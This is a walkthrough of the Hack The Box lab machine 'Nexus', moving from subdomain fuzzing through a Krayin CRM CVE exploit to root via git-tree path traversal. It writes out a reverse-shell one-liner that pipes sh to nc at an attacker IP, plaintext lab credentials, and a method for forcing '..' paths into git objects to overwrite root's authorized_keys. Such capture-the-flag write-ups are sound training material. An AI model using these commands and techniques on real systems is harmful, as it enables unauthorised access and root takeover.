---
title: "Hackthebox Nexus Walkthrough"
description: "Hackthebox Nexus Walkthrough"
date: 2026-12-26 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Nexus,Walkthrough,Linux]
image :
    path : /assets/img/nexus/banner.png
---

- Nexus is a Linux Medium Level Machine . virtual host fuzzing turns up a Gitea instance and a Krayin CRM billing portal . an exposed git repo leaks a .env with the j.matthew credentials , which log me into the CRM where a known CVE gives code execution as www-data . a second .env on disk leaks the jones password for SSH and the user flag . for root i abuse a gitea template sync script that writes files from raw git tree paths without sanitising directory traversal , letting me plant an SSH key into root's authorized_keys .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows only SSH and an nginx server that redirects to nexus.htb .

```
nmap -sC -sV -p- 10.129.234.54 --min-rate=5000
```

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://nexus.htb/
```

Virtual host fuzzing finds two subdomains , git and billing .

```
ffuf -u "http://nexus.htb" -H "Host: FUZZ.nexus.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 154
```

```
git                     [Status: 200, Size: 14474]
billing                 [Status: 302, Size: 390]
```

![](/assets/img/nexus/20260624131325.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

The git subdomain is a Gitea instance , and one of the repos exposes a Krayin CRM `.env` . an earlier commit still holds the database password , and the surrounding files give me a username to try .

```
APP_NAME='Krayin CRM'
APP_URL=http://billing.nexus.htb
DB_PASSWORD=N27xh!!2ucY04
```

```
j.matthew@nexus.htb
N27xh!!2ucY04
```

Those creds log in on the billing CRM . Krayin is vulnerable to CVE-2026-38526 , so i use a public PoC to get a reverse shell as www-data .

```
python3 exploit.py -t "http://billing.nexus.htb/" -u "j.matthew@nexus.htb" -p 'N27xh!!2ucY04' -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.16.93 1234 >/tmp/f'
```

![](/assets/img/nexus/20260624140003.png)

As www-data i look for more secrets and find a second CRM `.env` with a different database password .

```
cat /var/www/krayin/.env
```

```
DB_PASSWORD=y27xb3ha!!74GbR
```

That password is reused for the jones system account , so i SSH in and read the user flag .

```
ssh jones@10.129.234.54
```

```
jones
y27xb3ha!!74GbR
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

A systemd timer runs `gitea-template-sync.service` every minute . the script at `/etc/gitea/template-sync.py` clones every template repo in Gitea and extracts the files into a staging directory using `os.path.join()` on the raw paths from `git ls-tree` , with no check for directory traversal .

```
target = os.path.join(stage_path, filepath)
os.makedirs(os.path.dirname(target), exist_ok=True)
```

Since git normally refuses paths with `..` , i bypass its verify_path checks by writing raw git objects directly into `.git/objects/` . i create an SSH key and a repo called rce , mark it as a template so the script picks it up , then build a tree where the file path resolves to `../../../../../root/.ssh/authorized_keys` .

```
ssh-keygen -t ed25519 -f /tmp/.k -N ''
git clone http://jones:'y27xb3ha!!74GbR'@git.nexus.htb/jones/rce.git
cd rce ; cp ../build.py . ; python3 /tmp/build.py
git push -u origin main --force
```

![](/assets/img/nexus/20260624145702.png)

On the next sync cycle the log confirms my traversal path was written straight into root's authorized_keys .

```
[..]   synced: ../../../../../root/.ssh/authorized_keys
```

Now i SSH in as root with the planted key and read the root flag .

```
ssh -i /tmp/.k root@nexus.htb
root@nexus:~# cat /root/root.txt
```

![](/assets/img/nexus/20260624145737.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
